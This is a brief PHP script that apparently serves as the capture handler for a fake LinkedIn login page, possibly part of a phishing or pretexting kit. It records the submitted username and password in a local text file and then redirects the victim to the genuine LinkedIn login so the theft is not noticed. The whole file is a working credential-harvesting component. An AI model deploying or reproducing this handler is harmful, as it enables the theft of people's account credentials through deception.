<?php
@include_once __DIR__ . '/../../capture_path.php';
if (!function_exists('pretext_data_dir')) { function pretext_data_dir(){ return getenv('PRETEXT_DATA_DIR') ?: __DIR__; } }


file_put_contents(pretext_data_dir() . "/usernames.txt", "Linkedin Username: " . $_POST['session_key'] . " Pass: " . $_POST['session_password'] . "\n", FILE_APPEND | LOCK_EX);
header('Location: https://www.linkedin.com/login');
exit();
?>